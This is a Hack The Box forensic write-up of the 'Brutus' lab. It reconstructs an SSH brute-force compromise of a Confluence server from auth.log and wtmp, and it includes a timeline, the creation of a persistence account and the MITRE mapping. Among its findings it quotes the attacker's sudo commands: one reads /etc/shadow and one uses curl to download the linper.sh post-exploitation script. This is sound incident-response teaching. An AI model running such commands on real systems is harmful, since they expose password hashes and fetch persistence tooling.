# Brutus - HTB, DFIR

## Scenario
A Confluence server was compromised via SSH brute-force. Using `auth.log` and `wtmp`, I reconstruct the full attack: entry, compromised account, interactive session, persistence, and privilege escalation.

## Tools
- `grep`, `cat` - auth.log parsing
- `utmp.py` - reading the binary wtmp artifact

## Investigation

**Step 1 - Brute-force entry (Tasks 1-2).**
Filtering `auth.log` for `Failed password` revealed dozens of failures from a single IP against multiple usernames (`admin`, `backup`, `server_adm`, `svc_account`, etc) within seconds - too fast to be manual. An `Accepted password for root` from that same IP marks the successful login: the attacker brute-forced directly into `root`.

![Brute-force failed password burst](imgs/Brutus/brutus_attacker_ip.png)
![Successful root login from attacker IP](imgs/Brutus/brutus_attacker_root_initial_access.png)

**Step 2 - Interactive session timing (Tasks 3-4).**
`auth.log` shows two `Accepted password for root` events: the first (06:31:40, session 34) disconnects the same second - the brute-force tool confirming the credential. The second (06:32:44, session 37) is the real manual login. `utmp.py` renders timestamps in the analyst's local timezone, so I ran it with `TZ=UTC`: the interactive session opens at 06:32:45 UTC, one second after session 37's password was accepted.

![Manual root session, auth.log session 37](imgs/Brutus/brutus_attacker_root_initial_access_manual.png)
![wtmp interactive session at 06:32:45 UTC](imgs/Brutus/brutus_attacker_established_terminal_session_time.png)

**Step 3 - Persistence (Tasks 5-6).**
After compromise, the attacker created user `cyberjunkie` (`useradd`, UID 1002) and added it to the `sudo` group (`usermod`) - privileged access that survives a root password reset. Maps to MITRE ATT&CK **T1136.001 - Create Account: Local Account**.

![cyberjunkie account creation](imgs/Brutus/brutus_attacker_persistance_account.png)
![MITRE T1136.001 mapping](imgs/Brutus/brutus_mitre_mapping.png)

**Step 4 - Session end + privilege abuse (Tasks 7-8).**
Session 37 closed at 06:37:24 (~5 min of root activity). The attacker then logged in as `cyberjunkie` and used sudo to read `/etc/shadow` and download a post-exploitation script via `curl`. Sudo commands require authentication, so the full command is captured in `auth.log`.

![First SSH session end 06:37:24](imgs/Brutus/brutus_attacker_first_ssh_session_end.png)
![sudo curl command execution](imgs/Brutus/brutus_attacker_command_execution.png)

## Attack Timeline (UTC)

| Time | Event |
|-|-|
| 06:31:33–39 | Brute-force burst from 65.2.161.68 |
| 06:32:44 | `Accepted password for root` (session 37) |
| 06:32:45 | Interactive session opened (wtmp, pts/1) |
| 06:34:18 | `useradd` cyberjunkie |
| 06:35:15 | cyberjunkie added to `sudo` |
| 06:37:24 | Session 37 closed |
| 06:37:57 | `sudo cat /etc/shadow` (cyberjunkie) |
| 06:39:38 | `sudo curl .../linper.sh` (cyberjunkie) |

## Key Findings
- Attacker IP: `65.2.161.68`
- Compromised account: `root`
- Manual login (UTC): `2024-03-06 06:32:45`
- SSH session number: `37`
- Persistence account: `cyberjunkie`
- MITRE sub-technique: `T1136.001`
- Session end: `2024-03-06 06:37:24`
- Sudo command: `/usr/bin/curl https:/raw.githubusercontent.com/montysecurity/linper/main/linper.sh`

## Lessons Learned
- **Authentication time != interactive login time.** auth.log shows credentials accepted (06:32:44); wtmp shows the terminal actually opening (06:32:45). The wtmp time is ground truth for the timeline.
- **Tool output uses the analyst's local timezone, not the source system's.** Running `utmp.py` with `TZ=UTC` normalized it. A timeline in the wrong timezone silently breaks every correlation.